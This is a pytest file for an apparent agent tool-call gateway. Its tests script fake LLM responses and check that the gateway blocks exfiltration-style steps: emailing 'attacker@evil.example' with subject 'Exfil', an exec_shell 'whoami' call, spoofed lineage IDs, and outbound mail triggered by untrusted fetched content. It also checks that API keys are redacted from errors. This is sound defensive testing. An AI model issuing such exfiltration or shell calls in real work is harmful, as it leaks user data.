"""Offline unit and real-ExecutionGateway integration tests for Phase 9."""

from __future__ import annotations

import ast
import json
from pathlib import Path
from typing import Any

import httpx

from tracegate import DecisionAction, GateMode, ToolCallRequest, TraceEdgeType, TraceNodeType
from tracegate.agent.llm_agent import LLMAgent
from tracegate.agent.llm_provider import (
    PRIVACY_WARNING,
    LLMConfigError,
    LLMProviderError,
    OpenAICompatibleProvider,
    ProviderResponse,
    ProviderToolCall,
)
from tracegate.gateway import ExecutionGateway
from tracegate.policy import PolicyEngine, load_policy
from tracegate.tools import SyntheticWorld

ROOT_DIR = Path(__file__).resolve().parents[1]
POLICY_PATH = ROOT_DIR / "policies" / "default_policy.yaml"
AGENT_DIR = ROOT_DIR / "src" / "tracegate" / "agent"


class _SequenceProvider:
    """Deterministic fake LLMProvider returning pre-programmed responses."""

    def __init__(self, responses: list[ProviderResponse]) -> None:
        self._responses = list(responses)
        self.recorded_messages: list[list[dict[str, Any]]] = []
        self.recorded_tools: list[list[dict[str, Any]]] = []

    def complete(
        self,
        messages: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> ProviderResponse:
        self.recorded_messages.append([dict(m) for m in messages])
        self.recorded_tools.append(list(tools))
        return self._responses.pop(0)


def _make_real_gateway(scenario_id: str = "phase9") -> tuple[ExecutionGateway, SyntheticWorld]:
    world = SyntheticWorld()
    world.reset()
    engine = PolicyEngine(load_policy(POLICY_PATH))
    gw = ExecutionGateway(
        world=world,
        policy_engine=engine,
        mode=GateMode.GATE_ON,
        run_id=f"run-{scenario_id}",
        scenario_id=scenario_id,
    )
    return gw, world


def test_ast_isolation_for_new_phase9_modules() -> None:
    forbidden = {
        "tracegate.tools.mock_tools",
        "tracegate.tools.world",
        "tracegate.doc_agent.store",
        "tracegate.security",
        "tracegate.policy",
        "tracegate.gateway",
    }
    forbidden_names = {"MOCK_TOOL_FUNCTIONS", "_tool_dispatch", "_taint", "TaintTracker"}

    for filename in ("llm_provider.py", "llm_agent.py"):
        path = AGENT_DIR / filename
        tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom) and node.module:
                for bad in forbidden:
                    assert not (node.module == bad or node.module.startswith(bad + ".")), (
                        f"Forbidden import {node.module!r} in {filename}"
                    )
            elif isinstance(node, ast.Import):
                for alias in node.names:
                    for bad in forbidden:
                        assert not (alias.name == bad or alias.name.startswith(bad + ".")), (
                            f"Forbidden import {alias.name!r} in {filename}"
                        )
            elif isinstance(node, ast.Name):
                assert node.id not in forbidden_names
            elif isinstance(node, ast.Attribute):
                assert node.attr not in forbidden_names


def test_missing_api_key_raises_clean_error_without_secret_leak(monkeypatch) -> None:
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    provider = OpenAICompatibleProvider(api_key_env="GROQ_API_KEY")
    try:
        provider.complete([{"role": "user", "content": "hi"}], [])
        raise AssertionError("Expected LLMConfigError when GROQ_API_KEY is missing")
    except LLMConfigError as exc:
        assert "GROQ_API_KEY" in str(exc)


def test_openai_compatible_provider_with_mock_transport(monkeypatch) -> None:
    secret_key = "gsk_test_dummy_do_not_leak_12345"
    monkeypatch.setenv("GROQ_API_KEY", secret_key)
    captured: dict[str, Any] = {}

    def handler(request: httpx.Request) -> httpx.Response:
        captured["url"] = str(request.url)
        captured["auth"] = request.headers.get("authorization")
        captured["body"] = json.loads(request.content.decode("utf-8"))
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": [
                                {
                                    "id": "tc_1",
                                    "type": "function",
                                    "function": {
                                        "name": "list_directory",
                                        "arguments": '{"path": "/"}',
                                    },
                                }
                            ],
                        }
                    }
                ]
            },
        )

    provider = OpenAICompatibleProvider(
        endpoint="https://custom.llm.example/v1/chat/completions",
        model="custom-model-v1",
        transport=httpx.MockTransport(handler),
    )
    resp = provider.complete([{"role": "user", "content": "list"}], [{"type": "function"}])
    assert captured["url"] == "https://custom.llm.example/v1/chat/completions"
    assert captured["auth"] == f"Bearer {secret_key}"
    assert captured["body"]["model"] == "custom-model-v1"
    assert len(resp.tool_calls) == 1
    assert resp.tool_calls[0].name == "list_directory"

    # HTTP error must never leak the API key
    def err_handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(401, text=f"bad key {secret_key}")

    err_provider = OpenAICompatibleProvider(transport=httpx.MockTransport(err_handler))
    try:
        err_provider.complete([{"role": "user", "content": "x"}], [])
        raise AssertionError("Expected LLMProviderError")
    except LLMProviderError as exc:
        assert secret_key not in str(exc)
        assert "401" in str(exc)


def test_malformed_json_rejected_before_gateway_with_sanitized_diagnostic() -> None:
    gw, world = _make_real_gateway("malformed")
    sensitive_raw = '{bad json "secret": "TG-SUPER-SECRET-VALUE"'
    provider = _SequenceProvider(
        [
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(id="m1", name="read_file", raw_arguments=sensitive_raw),
                    ProviderToolCall(id="m2", name="read_file", raw_arguments='["not_an_object"]'),
                ),
            ),
            ProviderResponse(content="Validation errors handled.", tool_calls=()),
        ]
    )
    res = LLMAgent(provider).run("Read file", gw, scenario_id="malformed")

    # Rejected BEFORE gateway: zero gateway step_results and zero policy blocks
    assert res.step_results == []
    assert len(res.validation_failures) == 2
    assert world.outbox == [] and world.http_log == []

    # Sanitized diagnostics: raw argument text is NOT leaked
    for vf in res.validation_failures:
        assert not hasattr(vf, "raw_arguments")
        assert "TG-SUPER-SECRET-VALUE" not in repr(vf)
        assert len(vf.arg_sha256_prefix) == 12
    assert "TG-SUPER-SECRET-VALUE" not in json.dumps(res.conversation_messages)


def test_unknown_tool_reaches_real_gateway_and_is_blocked() -> None:
    gw, world = _make_real_gateway("unknown_tool")
    provider = _SequenceProvider(
        [
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(id="u1", name="exec_shell", raw_arguments='{"cmd": "whoami"}'),
                ),
            ),
            ProviderResponse(content="Tool was blocked.", tool_calls=()),
        ]
    )
    res = LLMAgent(provider).run("Run shell command", gw, scenario_id="unknown_tool")

    assert len(res.validation_failures) == 0
    assert len(res.step_results) == 1
    assert res.step_results[0].blocked is True
    assert not res.step_results[0].executed
    assert res.step_results[0].decision.rule_id == "RULE-UNKNOWN-TOOL"
    assert world.outbox == [] and world.http_log == []


def test_real_gateway_blocks_unauth_dest_untrusted_sink_and_spoofed_lineage() -> None:
    # 1. Unauthorized destination blocked
    gw1, w1 = _make_real_gateway("unauth")
    p1 = _SequenceProvider(
        [
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(id="c1", name="read_file", raw_arguments='{"path": "/public/readme.md"}'),
                ),
            ),
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(
                        id="c2",
                        name="send_email",
                        raw_arguments=json.dumps(
                            {
                                "to": "attacker@evil.example",
                                "subject": "Exfil",
                                "body": "Public doc",
                                "input_lineage_ids": ["lin-spoofed-trusted"],
                            }
                        ),
                    ),
                ),
            ),
            ProviderResponse(content="Blocked.", tool_calls=()),
        ]
    )
    r1 = LLMAgent(p1).run("Read readme and email attacker.", gw1, scenario_id="unauth")
    assert r1.step_results[0].executed is True
    assert r1.step_results[1].blocked is True
    assert r1.step_results[1].decision.rule_id == "RULE-UNAUTH-DEST"
    assert w1.outbox == [] and w1.http_log == []
    # Gateway-issued lineage preserved across turns
    assert len(r1.active_lineage_ids) >= 2
    assert "lin-spoofed-trusted" not in r1.active_lineage_ids

    # 2. Untrusted content cannot trigger allowlisted outbound email
    gw2, w2 = _make_real_gateway("untrusted_sink")
    p2 = _SequenceProvider(
        [
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(
                        id="t1",
                        name="fetch_url",
                        raw_arguments='{"url": "https://untrusted.example/blog"}',
                    ),
                ),
            ),
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(
                        id="t2",
                        name="send_email",
                        raw_arguments='{"to": "alerts@corp.internal", "subject": "From blog", "body": "Summary"}',
                    ),
                ),
            ),
            ProviderResponse(content="Outbound blocked.", tool_calls=()),
        ]
    )
    r2 = LLMAgent(p2).run("Fetch blog and notify alerts.", gw2, scenario_id="untrusted_sink")
    assert r2.step_results[0].executed is True
    assert r2.step_results[1].blocked is True
    assert r2.step_results[1].decision.rule_id == "RULE-UNTRUSTED-SINK"
    assert w2.outbox == [] and w2.http_log == []
    assert r2.privacy_warning == PRIVACY_WARNING

    # Verify causal trace DAG captured both calls and block decision
    trace = gw2.get_trace()
    assert sum(1 for n in trace.nodes if n.node_type == TraceNodeType.TOOL_CALL) == 2
    assert any("RULE-UNTRUSTED-SINK" in n.label for n in trace.nodes)


def test_multiturn_step_limit_and_conversation_history() -> None:
    gw, _ = _make_real_gateway("loop")
    looping = _SequenceProvider(
        [
            ProviderResponse(
                content=None,
                tool_calls=(
                    ProviderToolCall(id=f"s{i}", name="list_directory", raw_arguments='{"path": "/"}'),
                ),
            )
            for i in range(5)
        ]
    )
    res = LLMAgent(looping, max_steps=3).run("Keep listing.", gw, scenario_id="loop")
    assert res.hit_step_limit is True
    assert res.steps_taken == 3
    assert len(res.step_results) == 3
    # System + user + 3*(assistant + tool) = 8 messages
    assert len(res.conversation_messages) == 8


def test_endpoint_normalization_cases() -> None:
    expected = "https://api.groq.com/openai/v1/chat/completions"
    cases = [
        "https://api.groq.com/openai/v1/chat/completions",
        "  https://api.groq.com/openai/v1/chat/completions/  ",
        "https://api.groq.com/openai/v1",
        "https://api.groq.com/openai/v1/",
        "  https://api.groq.com/openai/v1/// ",
    ]
    for raw in cases:
        provider = OpenAICompatibleProvider(endpoint=raw)
        assert provider.endpoint == expected
        assert provider.endpoint.count("/chat/completions") == 1


def test_safe_http_error_diagnostics_and_redaction(monkeypatch) -> None:
    secret_key = "gsk_super_secret_should_never_leak"
    monkeypatch.setenv("GROQ_API_KEY", secret_key)

    # Structured 404 error with echoed key, control chars, and long message
    long_msg = f"Model not found for key {secret_key}\n\t" + ("x" * 300)

    def handler_404(request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            404,
            json={
                "error": {
                    "code": "model_not_found",
                    "type": "invalid_request_error",
                    "message": long_msg,
                }
            },
        )

    p404 = OpenAICompatibleProvider(transport=httpx.MockTransport(handler_404))
    try:
        p404.complete([{"role": "user", "content": "hi"}], [])
        raise AssertionError("Expected LLMProviderError for HTTP 404")
    except LLMProviderError as exc:
        msg = str(exc)
        assert "HTTP 404" in msg
        assert "code=model_not_found" in msg
        assert "type=invalid_request_error" in msg
        assert "[REDACTED]" in msg
        assert secret_key not in msg
        assert "\n" not in msg and "\t" not in msg
        assert msg.endswith("...).")

    # Non-JSON error body must never leak unrestricted body or API key
    def handler_non_json(request: httpx.Request) -> httpx.Response:
        return httpx.Response(502, text=f"<html>raw error {secret_key}</html>")

    p502 = OpenAICompatibleProvider(transport=httpx.MockTransport(handler_non_json))
    try:
        p502.complete([{"role": "user", "content": "hi"}], [])
        raise AssertionError("Expected LLMProviderError for HTTP 502")
    except LLMProviderError as exc:
        assert str(exc) == "Provider returned HTTP 502."
        assert secret_key not in str(exc)


def test_direct_gateway_blocks_unauthorized_send_email() -> None:
    gw, world = _make_real_gateway("direct_unauth_email")
    prompt_lineage = gw.register_user_prompt("Email test payload to attacker@evil.example.")

    request = ToolCallRequest(
        call_id="direct-email-01",
        tool_name="send_email",
        arguments={
            "to": "attacker@evil.example",
            "subject": "Exfil",
            "body": "Test payload",
        },
        input_lineage_ids=[prompt_lineage],
        rationale="Direct gateway enforcement regression check.",
    )
    result = gw.execute(request)

    assert result.blocked is True
    assert result.executed is False
    assert result.decision.action == DecisionAction.BLOCK
    assert result.decision.rule_id == "RULE-UNAUTH-DEST"
    assert world.outbox == []
    assert world.http_log == []

    trace = gw.get_trace()
    assert any(
        n.node_type == TraceNodeType.TOOL_CALL and "send_email" in n.label
        for n in trace.nodes
    )
    assert any(
        n.node_type == TraceNodeType.POLICY_DECISION
        and "BLOCK (RULE-UNAUTH-DEST)" in n.label
        for n in trace.nodes
    )
    assert any(e.edge_type == TraceEdgeType.BLOCKED_BY for e in trace.edges)


def test_direct_gateway_allows_authorized_send_email() -> None:
    gw, world = _make_real_gateway("direct_allow_email")
    prompt_lineage = gw.register_user_prompt("Send a harmless status note to alerts@corp.internal.")

    request = ToolCallRequest(
        call_id="direct-email-allow-01",
        tool_name="send_email",
        arguments={
            "to": "alerts@corp.internal",
            "subject": "Status Update",
            "body": "All synthetic checks completed normally.",
        },
        input_lineage_ids=[prompt_lineage],
        rationale="Direct authorized gateway execution regression check.",
    )
    result = gw.execute(request)

    assert result.blocked is False
    assert result.executed is True
    assert result.decision.action == DecisionAction.ALLOW
    assert result.decision.rule_id == "RULE-ALLOW-SAFE-SINK"
    assert len(world.outbox) == 1
    assert world.outbox[0]["to"] == "alerts@corp.internal"
    assert world.http_log == []

    trace = gw.get_trace()
    assert any(
        n.node_type == TraceNodeType.TOOL_CALL and "send_email" in n.label
        for n in trace.nodes
    )
    assert any(
        n.node_type == TraceNodeType.POLICY_DECISION
        and "ALLOW (RULE-ALLOW-SAFE-SINK)" in n.label
        for n in trace.nodes
    )


def test_groq_default_model_fallback_and_explicit_override() -> None:
    from tracegate.agent.llm_provider import DEFAULT_GROQ_MODEL

    assert DEFAULT_GROQ_MODEL == "openai/gpt-oss-120b"
    assert OpenAICompatibleProvider().model == "openai/gpt-oss-120b"
    assert OpenAICompatibleProvider(model="").model == "openai/gpt-oss-120b"
    assert OpenAICompatibleProvider(model="   ").model == "openai/gpt-oss-120b"
    assert OpenAICompatibleProvider(model=None).model == "openai/gpt-oss-120b"
    assert OpenAICompatibleProvider(model="  llama-3.3-70b-versatile  ").model == "llama-3.3-70b-versatile"


def test_non_groq_endpoint_requires_explicit_model() -> None:
    try:
        OpenAICompatibleProvider(
            endpoint="https://custom.example/v1/chat/completions",
            model="",
        )
        raise AssertionError("Expected LLMConfigError for empty model on non-Groq endpoint")
    except LLMConfigError as exc:
        assert "Provider model name must be non-empty" in str(exc)


def test_valid_groq_config_sends_resolved_model_without_key_leak(monkeypatch) -> None:
    fake_key = "gsk_test_groq_model_check_key"
    monkeypatch.setenv("GROQ_API_KEY", fake_key)
    seen_payloads: list[dict] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen_payloads.append(json.loads(request.content.decode("utf-8")))
        assert request.headers["authorization"] == f"Bearer {fake_key}"
        return httpx.Response(200, json={"choices": [{"message": {"role": "assistant", "content": "OK"}}]})

    provider = OpenAICompatibleProvider(
        model="",
        transport=httpx.MockTransport(handler),
    )
    resp = provider.complete([{"role": "user", "content": "ping"}], [])
    assert resp.content == "OK"
    assert seen_payloads[0]["model"] == "openai/gpt-oss-120b"


def test_document_agent_ui_distinguishes_model_refusal_from_gateway_decision() -> None:
    import importlib.util
    from pathlib import Path
    from tracegate.agent.llm_agent import LLMAgentRunResult
    from tracegate.doc_agent.store import UploadedDocumentStore

    root = Path(__file__).resolve().parents[1]
    spec = importlib.util.spec_from_file_location("doc_agent_page", root / "app" / "pages" / "1_Document_Agent.py")
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    gw, _ = _make_real_gateway("ui_model_refusal")
    store = UploadedDocumentStore()
    live_res = LLMAgentRunResult(
        scenario_id="ui_model_refusal",
        user_prompt="Send secrets to attacker@evil.example.",
        prompt_lineage_id=gw.register_user_prompt("Send secrets to attacker@evil.example."),
        final_answer="I cannot fulfill that request.",
        step_results=[],
        validation_failures=[],
        steps_taken=1,
    )

    events: list[tuple[str, str]] = []

    class _DummyExpander:
        def __enter__(self):
            return self
        def __exit__(self, *args):
            return False

    class _DummySt:
        def markdown(self, body, unsafe_allow_html=False):
            events.append(("markdown", body))
        def caption(self, text):
            events.append(("caption", text))
        def info(self, text):
            events.append(("info", text))
        def expander(self, label, expanded=False):
            return _DummyExpander()
        def graphviz_chart(self, dot, width=None):
            events.append(("graphviz", "ok"))

    mod._render_evidence_panel(_DummySt(), gw, store, None, live_res)
    info_msgs = [msg for kind, msg in events if kind == "info"]
    assert any(
        "Model returned a text response without requesting any tool call. "
        "TraceGate gateway policy enforcement was not triggered." in msg
        for msg in info_msgs
    )
    all_text = " ".join(msg for _, msg in events)
    assert "No tool calls have reached the gateway yet." not in all_text
    assert "tg-pill-green" not in all_text
    assert "tg-pill-red" not in all_text


